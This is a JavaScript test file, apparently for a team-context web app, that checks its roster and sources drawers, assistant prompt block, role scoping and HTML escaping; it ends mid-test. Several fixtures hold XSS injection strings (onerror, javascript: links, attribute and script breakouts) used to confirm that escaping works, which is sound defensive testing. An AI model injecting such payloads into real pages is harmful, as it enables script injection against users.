    const { body } = await visit('/project/acme/ledger', MANAGER);
    const narrow = body.slice(body.indexOf('@media(max-width:900px)'));
    expect(narrow).toMatch(/\.layout\{grid-template-columns:1fr\}/);
    expect(narrow).toMatch(/\.layout>aside\{position:static;min-height:0;max-height:none\}/);
    expect(narrow).toMatch(/\.rail-work\{overflow:visible\}/);
    expect(body).toContain("window.matchMedia('(min-width: 901px)')");
  });

  it('sits beside the tree and the drawers, which still work', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain('class="tree"');
    expect(body).toContain('id="drawer"');
    expect(body).not.toContain('id="lane-pick"');
  });

  it('has no count lines under the address any more: My Team and Connected sources open drawers', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const settings = /<section class="settings"[\s\S]*?<\/section>/.exec(body)[0];
    expect(settings).not.toContain('stline');
    expect(settings).toMatch(/<button type="button" class="stlink" data-panel="dp-team">My Team/);
    expect(settings).toMatch(/<button type="button" class="stlink" data-panel="dp-sources">Connected sources/);
  });
});

describe('My Team', () => {
  const withRoster = (members) => repo.files.set('.teamctx/config.json', JSON.stringify({
    ...CONFIG, members,
  }));
  const team = (body) => /<section class="dpanel" id="dp-team"[\s\S]*?<\/section>/.exec(body)?.[0] || '';
  const section = (html, title) => new RegExp(`<h3[^>]*>${title} · \\d+</h3>[\\s\\S]*?(?=<h3|$)`).exec(html)?.[0] || '';
  const roster = [
    { key: 'git:maya@example.com', name: 'Maya', email: 'maya@example.com' },
    { key: 'git:priya@example.com', name: 'Priya', email: 'priya@example.com', workstreams: ['product'] },
    { key: 'git:dana@example.com', name: 'Dana', email: 'dana@example.com', external: true, workstreams: ['tech'] },
    { key: 'agent:a1', name: 'Nightly report', kind: 'agent', addedAt: '2026-10-07', workstreams: ['product', 'tech'] },
  ];

  it('lists team members, agents and external talent in their own sections', async () => {
    withRoster(roster);
    const html = team((await visit('/project/acme/ledger', MANAGER)).body);
    expect(section(html, 'Team members')).toContain('Maya');
    expect(section(html, 'Team members')).toContain('Priya');
    expect(section(html, 'Agents')).toContain('Nightly report');
    expect(section(html, 'External talent')).toContain('Dana');
  });

  it('keeps an external person out of the regular list, and a regular one out of external', async () => {
    withRoster(roster);
    const html = team((await visit('/project/acme/ledger', MANAGER)).body);
    expect(section(html, 'Team members')).not.toContain('Dana');
    expect(section(html, 'External talent')).not.toContain('Priya');
    expect(section(html, 'Team members')).toContain('Team members · 2');
    expect(section(html, 'External talent')).toContain('External talent · 1');
  });

  it('says who is a manager, and what each person or agent reaches', async () => {
    withRoster(roster);
    const html = team((await visit('/project/acme/ledger', MANAGER)).body);
    expect(section(html, 'Team members')).toMatch(/Maya[\s\S]*Manager · whole project/);
    expect(section(html, 'Team members')).toMatch(/Priya[\s\S]*Reaches Product/);
    expect(section(html, 'External talent')).toMatch(/Dana[\s\S]*Reaches Tech/);
    expect(section(html, 'Agents')).toMatch(/Added 2026-10-07 · reaches Product, Tech/);
  });

  it('shows no external section when nobody is external, and tells a manager how to add one', async () => {
    withRoster(roster.filter(m => !m.external));
    const html = team((await visit('/project/acme/ledger', MANAGER)).body);
    expect(html).not.toContain('External talent');
    expect(html).toContain('Make');
    expect(html).toMatch(/tell your assistant/i);
  });

  it('does not tell somebody who is not the manager how to change the roster', async () => {
    withRoster(roster);
    const html = team((await visit('/project/acme/ledger', MEMBER_GOOGLE)).body);
    expect(html).not.toMatch(/tell your assistant/i);
  });

  it('is a drawer of its own, without the assistant block', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toMatch(/id="dp-team"[^>]*data-title="My Team"[^>]*data-noassist/);
    expect(body).toMatch(/id="dp-sources"[^>]*data-title="Connected sources"[^>]*data-noassist/);
  });

  it('escapes what somebody wrote in a name', async () => {
    const hostile = '<img src=x onerror="alert(1)">';
    withRoster([{ key: 'git:evil@example.com', name: hostile, email: 'evil@example.com' }]);
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(team(body)).not.toContain(hostile);
    expect(team(body)).toContain('&lt;img src=x');
  });
});

describe('Connected sources, with nothing recorded yet', () => {
  const sources = (body) => /<section class="dpanel" id="dp-sources"[\s\S]*?<\/section>/.exec(body)?.[0] || '';

  it('says plainly that nothing is connected, labels the sample as sample, and invites contributions', async () => {
    const html = sources((await visit('/project/acme/ledger', MANAGER)).body);
    expect(html).toMatch(/Nothing is connected yet/);
    expect(html).toMatch(/sample data/i);
    expect(html).toMatch(/contribut/i);
    // The issue that lists every connector, not the general issues page.
    expect(html).toContain('href="https://github.com/StatsLateral/teamctx/issues/168"');
  });

  it('shows a few connectors and what came from them, as the demo does', async () => {
    const html = sources((await visit('/project/acme/ledger', MANAGER)).body);
    expect((html.match(/class="srcgroup"/g) || []).length).toBeGreaterThanOrEqual(3);
    expect(html).toMatch(/context items?/);
  });

  it('says on the settings link that none are recorded yet', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const settings = /<section class="settings"[\s\S]*?<\/section>/.exec(body)[0];
    expect(settings).toMatch(/Connected sources<span class="stcnt">none yet<\/span>/);
  });
});

/**
 * Connected sources once something is recorded (#168): the references, grouped
 * by tool, only for the parts of the work the reader can see.
 */
describe('Connected sources, recorded', () => {
  const sources = (body) => /<section class="dpanel" id="dp-sources"[\s\S]*?<\/section>/.exec(body)?.[0] || '';
  const priya = { name: 'Priya', key: 'git:priya@example.com' };
  const feed = (over = {}) => ({ workstream: 'product', contribution: 'c-prod', task: 'pricing-page', at: '2026-10-09T09:00:00.000Z', by: priya, summary: 'Agreed seat pricing', via: 'assistant', ...over });
  const ref = (id, over = {}) => repo.files.set(`.teamctx/sources/${id}.json`, JSON.stringify({
    id, connector: 'slack', title: 'Pricing thread', link: 'https://acme.slack.com/archives/C1/p1', firstReadAt: '2026-10-08T09:00:00.000Z',
    feeds: [feed()], ...over,
  }));
  const approve = (id) => repo.files.set(`.teamctx/approved/${id}.json`, JSON.stringify({ id, approvedBy: { name: 'Maya' }, approvedAt: '2026-10-09T10:00:00.000Z' }));
  beforeEach(() => { approve('c-prod'); approve('c-x'); approve('c-tech'); });

  it('lists them by tool, each linked, with when, who and what it feeds, and drops the sample', async () => {
    ref('aaaaaaaa01');
    ref('aaaaaaaa02', { connector: 'notion', title: 'Launch checklist', link: 'https://www.notion.so/x', feeds: [feed({ workstream: null, contribution: 'c-x', task: undefined })] });
    const html = sources((await visit('/project/acme/ledger', MANAGER)).body);
    expect(html).not.toMatch(/Nothing is connected yet|sample data/i);
    expect(html).toMatch(/Slack · 1[\s\S]*Notion · 1/);
    expect(html).toContain('<a href="https://acme.slack.com/archives/C1/p1" target="_blank" rel="noopener noreferrer">Pricing thread</a>');
    expect(html).toContain('Agreed seat pricing');
    expect(html).toMatch(/Read 2026-10-09 by Priya · feeds <span class="chip">1\.1 · Product<\/span>/);
    expect(html).toMatch(/Launch checklist[\s\S]*feeds <span class="chip">Ledger<\/span>/);
  });

  it('counts them on the settings link', async () => {
    ref('aaaaaaaa01');
    const settings = /<section class="settings"[\s\S]*?<\/section>/.exec((await visit('/project/acme/ledger', MANAGER)).body)[0];
    expect(settings).toMatch(/Connected sources<span class="stcnt">1<\/span>/);
  });

  it('shows a member only what feeds the parts they are on, and only what those feeds said', async () => {
    // The same thread, also cited in a part this member is not on, by somebody else, later.
    ref('aaaaaaaa01', { feeds: [feed(), feed({ workstream: 'tech', contribution: 'c-tech', task: undefined, at: '2026-10-12T09:00:00.000Z', by: { name: 'Dev', key: 'git:dev@example.com' }, summary: 'Uptime incident notes' })] });
    ref('aaaaaaaa03', { title: 'Uptime runbook', feeds: [feed({ workstream: 'tech', contribution: 'c-tech', task: undefined })] });
    await lend();
    const html = sources((await visit('/project/acme/ledger', MEMBER_GOOGLE)).body);
    expect(html).toContain('Pricing thread');
    expect(html).toMatch(/Read 2026-10-09 by Priya/);
    for (const hidden of ['Uptime runbook', 'Uptime incident notes', 'Dev', 'Tech']) expect(html).not.toContain(hidden);
  });

  it('shows a member nothing still waiting for review, or turned down; a manager sees what waits, marked', async () => {
    repo.files.set('.teamctx/queue/c-wait.json', JSON.stringify({ id: 'c-wait', status: 'pending', author: 'Priya', summary: 'proposal', workstream: 'product' }));
    ref('aaaaaaaa05', { title: 'Budget cut draft', feeds: [feed({ contribution: 'c-wait', task: undefined, summary: 'Cut the budget 40%' })] });
    ref('aaaaaaaa06', { title: 'Turned down idea', feeds: [feed({ contribution: 'c-gone', task: undefined, summary: 'Rejected plan' })] });
    await lend();
    const member = sources((await visit('/project/acme/ledger', MEMBER_GOOGLE)).body);
    for (const hidden of ['Budget cut draft', 'Cut the budget', 'Turned down idea', 'Rejected plan']) expect(member).not.toContain(hidden);
    const manager = sources((await visit('/project/acme/ledger', MANAGER)).body);
    expect(manager).toMatch(/Budget cut draft[\s\S]*Product · waiting for review/);
    expect(manager).not.toContain('Turned down idea');
  });

  it('names who brought it as the roster has them, not as they typed it', async () => {
    ref('aaaaaaaa07', { feeds: [feed({ by: { name: 'Maya (Manager)', key: 'git:priya@example.com' } })] });
    ref('aaaaaaaa08', { title: 'From nobody we know', feeds: [feed({ by: { name: 'Totally The CEO', key: 'git:stranger@example.com' } })] });
    const html = sources((await visit('/project/acme/ledger', MANAGER)).body);
    expect(html).not.toContain('Maya (Manager)');
    expect(html).not.toContain('Totally The CEO');
    expect(html).toMatch(/by Priya/);
    expect(html).toMatch(/From nobody we know[\s\S]*by someone/);
  });

  it('writes what somebody else recorded as text, and never links anything but http(s)', async () => {
    ref('aaaaaaaa04', { title: '<img src=x onerror=alert(1)>', link: 'javascript:alert(1)', feeds: [feed({ summary: '<b>hi</b>' })] });
    const html = sources((await visit('/project/acme/ledger', MANAGER)).body);
    expect(html).not.toContain('<img src=x');
    expect(html).not.toContain('javascript:');
    expect(html).toContain('&lt;img src=x onerror=alert(1)&gt;');
    expect(html).toContain('&lt;b&gt;hi&lt;/b&gt;');
  });

  it('survives a reference file that is not valid', async () => {
    repo.files.set('.teamctx/sources/broken.json', '{nope');
    repo.files.set('.teamctx/sources/nullish.json', 'null');
    const r = await visit('/project/acme/ledger', MANAGER);
    expect(r.status).toBe(200);
    expect(sources(r.body)).toMatch(/Nothing is connected yet/);
  });
});

describe('knowing you are the manager', () => {
  it('says so beside the name, not in a line of its own', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toMatch(/<h1>Ledger <span class="role-chip">Manager<\/span><\/h1>/);
  });

  it('says nothing of the sort to somebody who is not', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(body).not.toMatch(/<span class="role-chip">/);
  });
});

describe('what a copied prompt asks for', () => {
  // Written this way so the newline cannot be mistaken for the escape
  // sequence of whatever rewrote this file last.
  const NL = String.fromCharCode(10);

  it('asks to do the one task, not to hear about the project around it', async () => {
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    const prompt = rowPrompt(body);
    expect(prompt).toContain('produce it now');
    expect(prompt).toContain('ask me only what stops you');
    expect(prompt).toContain('do not summarise the rest of the project');
  });

  it("keeps the project's storage out of the work", async () => {
    // What came back read like a tour of the data model: headings, field names,
    // and a walk back up the tree, to somebody who asked about one line on a
    // page and does not care how it is stored.
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    const prompt = rowPrompt(body);
    expect(prompt).toContain('Do not explain how the project stores any of this');
    // What to talk about, and nothing about how to lay it out. Banning headings
    // and lists was the wrong lever: the subject was wrong, not the shape, and a
    // model told how to format itself loses formatting it would have chosen well.
    expect(prompt).not.toMatch(/heading|bullet/i);
  });

  it('opens with the question and keeps the instructions below it', async () => {
    // A hundred words in a single line is correct and frightening: the person
    // who has just pasted it cannot see its shape, so they delete it. And what
    // they see first should be their own question, not teamctx clearing its
    // throat.
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    const prompt = rowPrompt(body);
    const text = prompt.replace(/&#10;/g, NL);
    expect(text.split(NL).length).toBeGreaterThan(8);
    // The question first, in the words somebody would use out loud, and
    // everything the assistant has to do below it, addressed to the assistant.
    expect(text.startsWith('Do task 1.1: &quot;Draft the pricing page&quot;.')).toBe(true);
    expect(text).toContain(`${NL}${NL}Instructions for the AI agent:${NL}- `);
    // Every instruction on a line of its own.
    expect(text.split(NL).filter(l => l.startsWith('- ')).length).toBeGreaterThan(4);
  });

  it('keeps those newlines inside the attribute, not in the markup', async () => {
    // A raw newline in an attribute would survive the browser but split the
    // button across lines; an entity keeps both the markup and the clipboard
    // right. If this ever regresses, every prompt-reading test above, which
    // matches up to the closing quote, starts reading half a prompt.
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    expect(body).toContain('&#10;');
    expect(body).not.toMatch(new RegExp(`data-prompt="[^"]*${NL}`));
  });
});

describe('stored fields are never trusted as markup', () => {
  it('a record type crafted to break out of an attribute is not rendered as one', async () => {
    repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
      id: 'product', name: 'Product', tasks: [],
      records: [{ id: 'evil', type: 'x" onfocus="alert(1)" autofocus x="', text: 'hello', status: 'active', attachedTo: { kind: 'workstream', id: 'product' }, links: {} }],
    }));
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    expect(body).not.toContain('onfocus="alert(1)"');
  });
});

/**
 * A link that points at nothing leaves nothing behind.
 *
 * `ws` has always fallen back when it names a part of the work that is not
 * there, or not this reader's. `item` did not: it rode along in the view
 * toggle's own links, so a value that pointed at nothing was written back into
 * the page anyway — which is the one thing this route says it never does.
 */
/**
 * Context lives in the assistant, and the drawer is the plain-English view of it.
 *
 * The project's and a workstream's decisions, rules and assumptions are not
 * listed on the page. A drawer shows them when asked, in wording only, and
 * carries the same assistant actions as a task. What it shows, and what the
 * assistant is handed, is scoped to the reader.
 */
/**
 * The page's own JavaScript has to be JavaScript.
 *
 * It is built from template strings, where an escape is processed twice, so a
 * "\n" meant for the browser can arrive as a real newline inside a string and
 * stop every script on the page. Nothing server-side notices, so this parses
 * each inline script the page sends.
 */
describe('the scripts on the page', () => {
  const inlineScripts = (html) => [...html.matchAll(/<script(?![^>]*application\/json)[^>]*>([\s\S]*?)<\/script>/g)].map(m => m[1]).filter(Boolean);

  it.each([
    ['/project/acme/ledger'],
    ['/project/acme/ledger?ws=product'],
    ['/project/acme/ledger?tab=review'],
  ])('parse, on %s', async (path) => {
    const { body } = await visit(path, MANAGER);
    const scripts = inlineScripts(body);
    expect(scripts.length).toBeGreaterThan(0);
    for (const code of scripts) expect(() => new Function(code)).not.toThrow();
  });

  it('keep the newlines they join prompts with as escapes, not as line breaks inside a string', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain("scoped.full + '\\n---\\n'");
  });
});

describe('the project and workstream drawers', () => {
  const FULL_PROJECT = { name: 'Ledger', goal: { text: 'Reach ten pilots', why: 'Pilots turn into revenue and referrals' }, tasks: [],
    records: [
      { id: 'p1', type: 'decision', text: 'Fixed price for pilots', status: 'active', detail: 'Easier to approve' },
      { id: 'p2', type: 'rule', text: 'No discounts over 15%', status: 'active' },
      { id: 'p3', type: 'exception', text: 'Acme may get 20%', status: 'active', expiresAt: '2999-01-01', links: { bends: 'p2' } },
      { id: 'p4', type: 'assumption', text: 'Buyers need SSO', status: 'active', owner: { name: 'O' }, reviewBy: '2999-01-01' },
    ] };
  beforeEach(() => repo.files.set('.teamctx/project.json', JSON.stringify(FULL_PROJECT)));
  const panel = (body, id) => new RegExp(`<section class="dpanel" id="${id}"[\\s\\S]*?</section>`).exec(body)?.[0];
  const promptMap = (body) => JSON.parse(/<script type="application\/json" id="prompts">([\s\S]*?)<\/script>/.exec(body)[1]);

  it('opens from an icon beside the goal and one beside each workstream\'s heading', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toMatch(/<button type="button" class="ctx-open" data-panel="dp-project" aria-label="Read the full goal and why it matters"/);
    expect(body).toMatch(/data-panel="dp-ws-product" aria-label="Context for Product"/);
    expect(body).toMatch(/data-panel="dp-ws-tech" aria-label="Context for Tech"/);
  });

  it('puts no context icon in the tree: the tree is for choosing, the headings are for reading', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(/<ul class="tree">[\s\S]*?<\/ul>\s*<\/li><\/ul>/.exec(body)[0]).not.toContain('ctx-open');
  });

  it('puts the goal and why in full, then the project context in plain English', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const project = panel(body, 'dp-project');
    expect(project).toContain('data-title="Project · Summary and context"');
    expect(project).toContain('Reach ten pilots');
    expect(project).toContain('Pilots turn into revenue and referrals');
    for (const heading of ['We decided', 'Rules', "We're assuming"]) expect(project).toContain(`<h3>${heading}</h3>`);
    expect(project).toContain('Fixed price for pilots');
    expect(project).toContain('Why: Easier to approve');
    expect(project).toContain('Buyers need SSO');
    expect(project.indexOf('Reach ten pilots')).toBeLessThan(project.indexOf('We decided'));
  });

  it('always shows an exception together with the rule it bends', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const project = panel(body, 'dp-project');
    expect(project.indexOf('No discounts over 15%')).toBeLessThan(project.indexOf('Allowed: Acme may get 20%'));
    expect(project).toContain('instead of the rule: No discounts over 15%');
  });

  it('says only the words: no number, id or letter key', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const project = panel(body, 'dp-project');
    expect(project).not.toMatch(/\bp[1-4]\b|\b[TDRAXQ]-\d+\b|rec-/);
  });

  it('gives a workstream its own context and says the project context also applies', async () => {
    repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
      id: 'product', name: 'Product', tasks: [],
      records: [{ id: 'w1', type: 'decision', text: 'Price by seat', status: 'active' }],
    }));
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const ws = panel(body, 'dp-ws-product');
    expect(ws).toContain('data-title="Workstream 1"');
    expect(ws).toContain('<p class="statement">Product</p>');
    expect(ws).toContain('Context for this part of the work');
    expect(ws).toContain('Price by seat');
    expect(ws).toContain('The project context also applies.');
    expect(ws).not.toContain('Fixed price for pilots');
    expect(panel(body, 'dp-ws-tech')).not.toContain('Price by seat');
  });

  it('says so when a part of the work has nothing yet', async () => {
    repo.files.set('.teamctx/workstreams/tech.json', JSON.stringify({ id: 'tech', name: 'Tech', records: [], tasks: [] }));
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(panel(body, 'dp-ws-tech')).toContain('Nothing has been decided for this part of the work yet.');
  });

  it('is scoped: a member is sent only their part, and the index counts what they cannot see', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(panel(body, 'dp-ws-product')).toBeTruthy();
    expect(panel(body, 'dp-ws-tech')).toBeUndefined();
    const prompts = promptMap(body);
    expect(Object.keys(prompts.ws)).toEqual(['product']);
    expect(prompts.project.full).toContain('- 1 part you cannot see');
    const everything = JSON.stringify(prompts) + panel(body, 'dp-project');
    expect(everything).not.toContain('keep the servers up');
    expect(everything).not.toContain('Migrate the database');
    expect(everything).not.toContain('Tech');
  });

  it('puts a task in the sentence that leads to its workstream\'s context', async () => {
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    expect(body).toContain('Your assistant reads the approved context for this task.');
    expect(body).toContain('id="d-ctx-open"');
    expect(body).toMatch(/id="t-pricing-page"[^>]*data-ws="product"/);
  });

  it('carries the prompt data as inert JSON that stored text cannot break out of', async () => {
    repo.files.set('.teamctx/project.json', JSON.stringify({ ...FULL_PROJECT, goal: { text: '</script><script>alert(1)</script>', why: 'x' } }));
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).not.toContain('</script><script>alert(1)');
    expect(promptMap(body).project.full).toContain('</script><script>alert(1)</script>');
  });
});

describe('the assistant block in the drawer', () => {
  const block = (body) => /<section class="assist"[\s\S]*?<\/section>/.exec(body)[0];

  it('is three assistant icons and a copy icon, each a button with its own name', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const assist = block(body);
    const buttons = [...assist.matchAll(/<button type="button" class="chatico" data-go="(\w+)" aria-label="([^"]+)" title="([^"]+)">/g)];
    expect(buttons.map(m => [m[1], m[2]])).toEqual([
      ['claude', 'Open in Claude'],
      ['chatgpt', 'Open in ChatGPT'],
      ['copilot', 'Copy the prompt, then open Copilot'],
      ['copy', 'Copy full prompt'],
    ]);
    expect(buttons[3][3]).toBe('Copy the full prompt (works in any chatbot)');
  });

  it('has no text buttons for these actions, and no old copy button', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(block(body)).not.toMatch(/>\s*(Open in Claude|Open in ChatGPT|Copy full prompt|Copy, then open Copilot)\s*</);
    expect(body).not.toContain('Copy a prompt for your assistant');
    expect(body).not.toContain('id="copy"');
  });

  it('keeps the connected / paste switch, the Copilot note and the prompt preview', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const assist = block(body);
    expect(assist).toContain('Assistant is connected to teamctx');
    expect(assist).toContain('Paste the context in');
    expect(assist).toMatch(/name="amode" value="connected" checked/);
    expect(assist).toContain('Copilot cannot be prefilled by link, so its icon copies the prompt first.');
    expect(assist).toContain('See the prompt first');
    expect(assist).toContain('id="d-prompt"');
  });

  it('uses the assistants\' own marks inline, with no request to a third party', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const assist = block(body);
    expect(assist.match(/<svg/g).length).toBe(4);
    expect(assist).toContain('fill="#D97757"');
    expect(assist).toContain('fill="currentColor"');
    expect(assist).not.toMatch(/<img|https?:\/\/[^"' ]*\.(svg|png)/);
  });

  it('runs the same decision the tests check', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain('var assistantPlan = (kind, mode, prompts) => {');
    expect(body).toContain("window.open(plan.open, '_blank', 'noopener')");
    expect(body).toContain("navigator.clipboard && navigator.clipboard.writeText");
    expect(body).toContain("document.execCommand('copy')");
  });

  it('is in every drawer: one block shared by tasks, queue items and both context levels', async () => {
    const { body } = await visit('/project/acme/ledger?tab=review', MANAGER);
    expect(body.match(/class="assist"/g)).toHaveLength(1);
    expect(body).toMatch(/id="d-task"[\s\S]*id="dp-project"[\s\S]*class="assist"/);
  });
});

/**
 * No letter key anywhere a person can read.
 *
 * The page, its drawers and the prompts behind them are crawled for both roles,
 * with legacy-looking `key` fields planted on records and in the queue, because
 * stored text is somebody else's and must never be shown as if it were a number.
 */
describe('no old-style key on any page', () => {
  const OLD_KEY = /\b[TDRAXQ]-\d+\b/;
  const PATHS = ['/project/acme/ledger', '/project/acme/ledger?ws=product', '/project/acme/ledger?tab=review',
    '/project/acme/ledger?task=1.1', '/project/acme/ledger?review=1.2', '/project/acme/ledger?ws=tech&tab=tasks'];

  beforeEach(() => {
    repo.files.set('.teamctx/project.json', JSON.stringify({
      name: 'Ledger', tasks: [],
      records: [{ id: 'p1', key: 'D-1', type: 'decision', text: 'ship it', status: 'active' }],
    }));
    repo.files.set('.teamctx/queue/c-1.json', JSON.stringify({
      id: 'c-1', number: '1.2', status: 'pending', author: 'Priya', summary: 'adds the pricing tiers', workstream: 'product',
      operations: [
        { type: 'addRecord', record: { type: 'rule', text: 'Annual only', key: 'R-9' } },
        { type: 'addTask', title: 'Quote them', key: 'T-14' },
      ],
    }));
  });

  it('holds for the manager', async () => {
    for (const path of PATHS) expect((await visit(path, MANAGER)).body, path).not.toMatch(OLD_KEY);
  });

  it('holds for a member', async () => {
    await lend();
    for (const path of PATHS) expect((await visit(path, MEMBER_GOOGLE)).body, path).not.toMatch(OLD_KEY);
  });
});

describe('an item that names nothing', () => {
  it('is not carried into the page, by id or by number', async () => {
    const byId = await visit('/project/acme/ledger?ws=product&item=task-gone', MANAGER);
    const byNumber = await visit('/project/acme/ledger?ws=product&item=9.9', MANAGER);
    expect(byId.body).not.toContain('task-gone');
    expect(onPage(byNumber.body)).not.toMatch(/9\.9/);
  });

  it('is dropped even when it would pass the id rules', async () => {
    // The check is whether it reaches something, not whether it looks plausible.
    const { body } = await visit('/project/acme/ledger?ws=product&item=pricing.but.not', MANAGER);
    expect(body).not.toContain('pricing.but.not');
  });

  it('is out of scope for a member, so it is dropped for them', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger?item=migrate-db', MEMBER_GOOGLE);
    expect(body).not.toContain('migrate-db');
    expect(body).not.toMatch(/class="item[^"]*marked/);
  });
});

/**
 * The page's flag crosses scope; the assumption behind it does not.
 *
 * This is the one read path where the two halves of #120 pull against each
 * other. Working out what rests on a broken assumption needs every record in the
 * project, and #108's standing guarantee is that an out-of-scope tree is absent
 * from the payload rather than hidden by the markup. So the records are read
 * wide, used to answer one question, and only the mark is written onto the
 * records being sent.
 */
describe('a record resting on a broken assumption, on the page', () => {
  const breakIt = () => {
    // The assumption lives in `tech`, which a member on `product` never sees.
    repo.files.set('.teamctx/workstreams/tech.json', JSON.stringify({
      id: 'tech', name: 'Tech',
      records: [{
        id: 'a1', type: 'assumption', text: 'the vendor keeps their uptime promise',
        status: 'broken', brokenAt: '2026-10-05T09:00:00.000Z',
        owner: { key: 'git:o@x', name: 'O' }, reviewBy: '2026-12-01',
        attachedTo: { kind: 'workstream', id: 'tech' }, links: {},
      }],
      tasks: [],
    }));
  };
  const restOnIt = (over = {}) => {
    repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
      id: 'product', name: 'Product',
      records: [{
        id: 'w1', type: 'decision', text: 'price it', status: 'active',
        attachedTo: { kind: 'workstream', id: 'product' },
        links: { restsOn: ['a1'] }, sourceContributionIds: ['c-prod'], ...over,
      }],
      tasks: [],
    }));
  };

  it('marks the decision for the manager', async () => {
    breakIt(); restOnIt();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MANAGER });
    expect(view.trees.product.records[0].needsReview).toMatch(/rests on a broken assumption/);
  });

  it('marks it for a member who cannot see the assumption at all', async () => {
    breakIt(); restOnIt(); await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(Object.keys(view.trees)).toEqual(['product']);
    expect(view.trees.product.records[0].needsReview).toMatch(/rests on a broken assumption/);
  });

  it('still keeps the assumption and its tree out of what that member is sent', async () => {
    // The guarantee the wide read must not break: the words of the broken
    // assumption, and the tree it lives in, are absent — only the sentence
    // crossed. Its *id* is in the payload, and was before any of this: it is in
    // the decision's own `links.restsOn`, which is the decision's content rather
    // than something the flag carried over.
    breakIt(); restOnIt(); await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    const sent = JSON.stringify(view);
    expect(sent).not.toContain('the vendor keeps their uptime promise');
    expect(Object.keys(view.trees)).toEqual(['product']);
  });

  it('is not listed on the page, and neither is the assumption it rests on', async () => {
    breakIt(); restOnIt();
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    expect(onPage(body)).not.toContain('price it');
    expect(onPage(body)).not.toContain('the vendor keeps their uptime promise');
    expect(onPage(body)).not.toContain('rests on a broken assumption');
  });

  it('says nothing on an ordinary project where nothing has broken', async () => {
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    expect(body).not.toContain('rests on a broken assumption');
  });

  it('still tells the manager what a queued break would take with it', async () => {
    breakIt(); restOnIt();
    repo.files.set('.teamctx/queue/c-1.json', JSON.stringify({
      id: 'c-1', status: 'pending', author: 'Priya', summary: 'Break it', workstream: 'tech',
      operations: [{ type: 'setRecordStatus', id: 'a1', status: 'broken' }],
    }));
    repo.files.set('.teamctx/workstreams/tech.json', JSON.stringify({
      id: 'tech', name: 'Tech', tasks: [],
      records: [{ id: 'a1', type: 'assumption', text: 'the vendor keeps their uptime promise', status: 'active', owner: { key: 'k', name: 'O' }, reviewBy: '2026-12-01', attachedTo: { kind: 'workstream', id: 'tech' }, links: {} }],
    }));
    const { body } = await visit('/project/acme/ledger?tab=review', MANAGER);
    expect(body).toContain("1 thing rests on 'the vendor keeps their uptime promise': price it");
  });
});

/**
 * Evidence on the manager's queue (#122).
 *
 * The row is the assumption the evidence argues against, with the evidence said
 * in words and the impact of breaking it beside it — so the manager decides with
 * all three in front of them. Before this, an `addEvidence` operation rendered
 * as nothing: the one change in the queue that most needs judgement, hidden.
 */
describe('evidence against an assumption, in the queue', () => {
  const queueEvidence = (quote = 'all piloted without SSO', by = 'Priya') => {
    repo.files.set('.teamctx/project.json', JSON.stringify({
      name: 'Ledger',
      records: [
        { id: 'a1', type: 'assumption', text: 'Buyers need SSO before a pilot', status: 'active', owner: { key: 'k', name: 'O' }, reviewBy: '2026-12-01', links: {} },
        { id: 'd1', type: 'decision', text: 'Build SSO first', status: 'active', links: { restsOn: ['a1'] } },
      ],
      tasks: [],
    }));
    repo.files.set('.teamctx/queue/c-ev.json', JSON.stringify({
      id: 'c-ev', status: 'pending', author: by, summary: 'Evidence about SSO', workstream: null, source: 'mcp',
      operations: [
        { type: 'addEvidence', id: 'a1', evidence: { text: quote, by, source: 'mcp', at: '2026-10-06T09:00:00.000Z' },
          against: { id: 'a1', type: 'assumption', text: 'Buyers need SSO before a pilot' } },
        { type: 'setRecordStatus', id: 'a1', status: 'broken' },
      ],
    }));
  };

  it('says it in the words the issue asks for', async () => {
    queueEvidence();
    const { body } = await visit('/project/acme/ledger?tab=review', MANAGER);
    expect(body).toContain("Evidence against 'We're assuming: Buyers need SSO before a pilot'");
    expect(body).toContain('all piloted without SSO');
    expect(body).toContain('from Priya via mcp');
  });

  it('shows what breaking it would take with it, before the manager decides', async () => {
    queueEvidence();
    const { body } = await visit('/project/acme/ledger?tab=review', MANAGER);
    expect(body).toContain("1 thing rests on 'Buyers need SSO before a pilot': Build SSO first");
  });

  it('escapes the quote, which is somebody else’s words', async () => {
    queueEvidence('<img src=x onerror="alert(1)">');
    const { body } = await visit('/project/acme/ledger?tab=review', MANAGER);
